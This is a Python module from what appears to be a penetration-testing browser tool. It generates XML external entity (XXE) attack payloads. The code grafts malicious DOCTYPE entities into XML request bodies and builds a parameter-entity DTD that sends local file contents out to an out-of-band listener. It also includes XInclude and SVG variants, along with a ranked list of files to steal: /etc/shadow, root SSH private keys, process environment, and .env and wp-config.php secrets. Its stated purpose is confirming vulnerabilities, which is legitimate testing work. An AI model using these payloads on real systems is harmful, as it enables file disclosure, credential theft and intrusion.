#------------------------------------------------------------------------------
# Wyrm — wyrm/security/xxe.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""XML external entity (XXE) — confirmation, file disclosure and out-of-band proof.

A request that sends XML is only a *suspected* XXE until the parser is shown to resolve an external entity.
This promotes that suspicion to a confirmed finding the way a bug hunter does by hand, non-destructively:

1. **Out-of-band callback (blind).** Graft a ``<!DOCTYPE>`` that defines an external entity pointing at Wyrm's
   OOB listener and reference it in the document. A single callback proves the parser fetched our URL — XXE —
   even when nothing is reflected back. One HTTP GET, nothing read/written on the target.
2. **In-band file read.** Define an entity that reads a local system file (``/etc/passwd`` / ``win.ini``) and
   reference it; if the file's signature comes back, that is XXE with arbitrary file disclosure. A curated
   escalation set (SSH keys, app secrets, cloud creds) maps each leak to the access it unlocks.
3. **Out-of-band data exfiltration (blind + data).** When the file isn't reflected, emit the malicious
   external **parameter-entity DTD** (host it on the OOB listener) plus the in-request payload that pulls it
   in — the classic error/OOB exfil chain, ready to copy.
4. **XInclude fallback.** When the body is embedded into XML server-side and you can't add a ``DOCTYPE``,
   an ``XInclude`` payload reads a file without one.

This module is pure logic (no Qt, no network): it builds payloads, grafts entities into an XML body, and
decides whether a response shows a leaked file. The panel does the sending and the OOB polling. Fully
unit-tested.
"""
from __future__ import annotations

import re

# --------------------------------------------------------------------------------------------------
# XML detection + entity grafting
# --------------------------------------------------------------------------------------------------

#: A DOCTYPE may only appear in the prolog, but the entity we add goes right after the XML declaration.
_XMLDECL = re.compile(r"\s*<\?xml[^>]*\?>")
#: An existing DOCTYPE we must not duplicate.
_HAS_DOCTYPE = re.compile(r"<!DOCTYPE", re.IGNORECASE)


def is_xml(headers: dict | None, body) -> bool:
    """True when the request looks like it carries an XML body (by Content-Type or by shape).

    Mirrors the scanner's detection so the Tools confirm step agrees with the passive finding: an
    ``xml`` content-type, an ``<?xml`` prolog, or an element-then-close-tag shape."""
    if not body or not isinstance(body, str):
        return False
    hdrs = headers or {}
    ct = " ".join(str(v) for k, v in hdrs.items() if str(k).lower() == "content-type").lower()
    if "xml" in ct:
        return True
    b = body.lstrip()
    return b.startswith("<?xml") or bool(re.match(r"<[a-zA-Z][\w:.-]*[\s>]", b) and "</" in b)


def _inject_first_text(xml: str, value: str) -> tuple[str, bool]:
    """Replace the first non-empty text node in `xml` with `value`. Returns (new_xml, replaced?)."""
    done = {"v": False}

    def repl(m):
        done["v"] = True
        return ">" + value + "<"

    # a '>' followed by text with at least one non-space char (and no markup chars), then '<'
    out = re.sub(r">(?=[^<>&]*[^\s<>&])[^<>&]*<", repl, xml, count=1)
    return out, done["v"]


def inject_entity(body: str, entity_def: str, ref: str) -> str | None:
    """Graft a ``<!DOCTYPE wyrm [ entity_def ]>`` into `body` and reference it (`ref`) in the first text node.

    Returns the modified XML, or ``None`` when the body already has a DOCTYPE (we don't stack them) or has no
    text node to carry the reference (an unreferenced entity proves nothing)."""
    if not body or _HAS_DOCTYPE.search(body):
        return None
    doctype = f"<!DOCTYPE wyrm [ {entity_def} ]>"
    m = _XMLDECL.match(body)
    base = (body[:m.end()] + doctype + body[m.end():]) if m else (doctype + body)
    out, ok = _inject_first_text(base, ref)
    return out if ok else None


# --------------------------------------------------------------------------------------------------
# Step 1 — out-of-band callback (blind proof)
# --------------------------------------------------------------------------------------------------

def oob_entity_def(oob_url: str) -> str:
    """The external-entity definition whose only action is a fetch of the OOB `oob_url`."""
    u = _clean_url(oob_url)
    return f'<!ENTITY xxe SYSTEM "{u}">'


def oob_payload(body: str, oob_url: str) -> str | None:
    """A full XML body that makes the parser fetch the OOB listener via an external entity (blind XXE proof)."""
    return inject_entity(body, oob_entity_def(oob_url), "&xxe;")


def _clean_url(url: str) -> str:
    """Strip characters that would break out of the entity's quoted SYSTEM literal."""
    return (url or "").replace('"', "").replace("'", "").replace(">", "").replace("<", "").strip()


# --------------------------------------------------------------------------------------------------
# Step 2 — in-band file read + escalation mapping
# --------------------------------------------------------------------------------------------------

#: path -> (compiled signature, human label) used to confirm a genuine leak, not a coincidental echo.
FILE_SIGNATURES: dict[str, tuple[re.Pattern, str]] = {
    "file:///etc/passwd": (re.compile(r"root:.*?:0:0:", re.DOTALL), "/etc/passwd (Unix user list)"),
    "file:///c:/windows/win.ini": (re.compile(r"\[fonts\]|\[extensions\]|for 16-bit app support", re.IGNORECASE),
                                    "C:\\Windows\\win.ini (Windows)"),
}

#: Curated escalation reads — once arbitrary file read is confirmed, the access each leak unlocks. Ordered by
#: impact so the panel can read the highest-value files first.
FILE_TARGETS: list[tuple[str, str]] = [
    ("file:///etc/passwd", "Confirms arbitrary file read on a Unix host."),
    ("file:///c:/windows/win.ini", "Confirms arbitrary file read on a Windows host."),
    ("file:///etc/shadow", "Password hashes — offline cracking to valid OS credentials."),
    ("file:///root/.ssh/id_rsa", "Root's SSH private key — direct shell as root."),
    ("file:///home/www-data/.ssh/id_rsa", "Service-user SSH key — shell as the app user."),
    ("file:///proc/self/environ", "Process environment — secrets, tokens and DB URLs passed as env vars."),
    ("file:///var/www/html/wp-config.php", "WordPress DB credentials and auth salts."),
    ("file:///var/www/html/.env", "Laravel/Node .env — APP_KEY, DB and third-party secrets."),
    ("file:///app/config/database.yml", "Rails DB credentials."),
    ("file:///etc/hosts", "Internal host mapping — pivots for further SSRF/XXE."),
]


def file_read_payload(body: str, path: str) -> str | None:
    """An XML body whose entity reads the local `path` and reflects it into the first text node."""
    return inject_entity(body, f'<!ENTITY xxe SYSTEM "{_clean_url(path)}">', "&xxe;")


def file_leaked(response: str) -> str | None:
    """The human label of the first known system file whose signature appears in `response`, else ``None``.

    Matching a signature (``root:…:0:0:`` / ``[fonts]``) rather than the literal path avoids calling a reflected
    request a leak."""
    resp = response or ""
    for _path, (sig, label) in FILE_SIGNATURES.items():
        if sig.search(resp):
            return label
    return None


def read_leads(path: str) -> str:
    """The escalation note for an escalation-read `path` (empty string when it isn't in the curated set)."""
    for p, note in FILE_TARGETS:
        if p == path:
            return note
    return ""


# --------------------------------------------------------------------------------------------------
# Step 3 — out-of-band data exfiltration via parameter entities (blind + data)
# --------------------------------------------------------------------------------------------------

def param_entity_dtd(oob_url: str, path: str = "file:///etc/passwd") -> str:
    """The malicious external **DTD** for OOB file exfiltration — host it where the target can fetch it.

    It reads `path`, folds it into a URL to the OOB listener, and forces the parser to request that URL so the
    file contents arrive as the query string (works when the file isn't reflected in the response)."""
    u = _clean_url(oob_url).rstrip("/")
    p = _clean_url(path)
    return (f'<!ENTITY % file SYSTEM "{p}">\n'
            f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'{u}/?x=%file;\'>">\n'
            f"%eval;\n%exfil;")


def param_entity_payload(body: str, dtd_url: str) -> str | None:
    """The in-request XML that pulls in the hosted exfil DTD (`dtd_url`) as a parameter entity."""
    if not body or _HAS_DOCTYPE.search(body):
        return None
    u = _clean_url(dtd_url)
    doctype = f'<!DOCTYPE wyrm [ <!ENTITY % dtd SYSTEM "{u}"> %dtd; ]>'
    m = _XMLDECL.match(body)
    return (body[:m.end()] + doctype + body[m.end():]) if m else (doctype + body)


# --------------------------------------------------------------------------------------------------
# Step 4 — XInclude fallback (no DOCTYPE allowed)
# --------------------------------------------------------------------------------------------------

def xinclude_payload(path: str = "file:///etc/passwd") -> str:
    """A single element that reads a file via ``XInclude`` — for when user input is grafted into a server-side
    XML document and you cannot control the ``DOCTYPE`` (so classic entities are out)."""
    p = _clean_url(path)
    return ('<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
            f'<xi:include parse="text" href="{p}"/></foo>')


def svg_payload(oob_url: str) -> str:
    """An SVG carrying an external entity — XXE through an image/SVG upload or an SVG-accepting endpoint."""
    u = _clean_url(oob_url)
    return ('<?xml version="1.0"?>'
            f'<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "{u}"> ]>'
            '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"><text>&xxe;</text></svg>')


# --------------------------------------------------------------------------------------------------
# Verdicts
# --------------------------------------------------------------------------------------------------

def verdict_oob(oob_hit: bool) -> dict:
    """Blind XXE is confirmed only when the OOB listener saw the callback token."""
    return {"confirmed": bool(oob_hit),
            "detail": ("Callback received — the XML parser resolved our external entity and fetched the OOB "
                       "listener: XML external entity injection confirmed." if oob_hit else
                       "No callback within the watch window. The parser may have entities disabled (good), the "
                       "target may not reach your OOB listener, or the payload wasn't parsed as XML. Try the "
                       "in-band file read, or the parameter-entity exfil DTD.")}


def verdict_file(leaked_label: str | None) -> dict:
    """In-band XXE is confirmed when a known system file's signature came back."""
    if leaked_label:
        return {"confirmed": True,
                "detail": f"A local system file was returned through the external entity — {leaked_label}. "
                          "XXE with arbitrary file disclosure confirmed."}
    return {"confirmed": False,
            "detail": "No known file signature in the response. The file may not be reflected in-band; use the "
                      "OOB callback to prove blind XXE, or the parameter-entity DTD to exfiltrate the contents."}
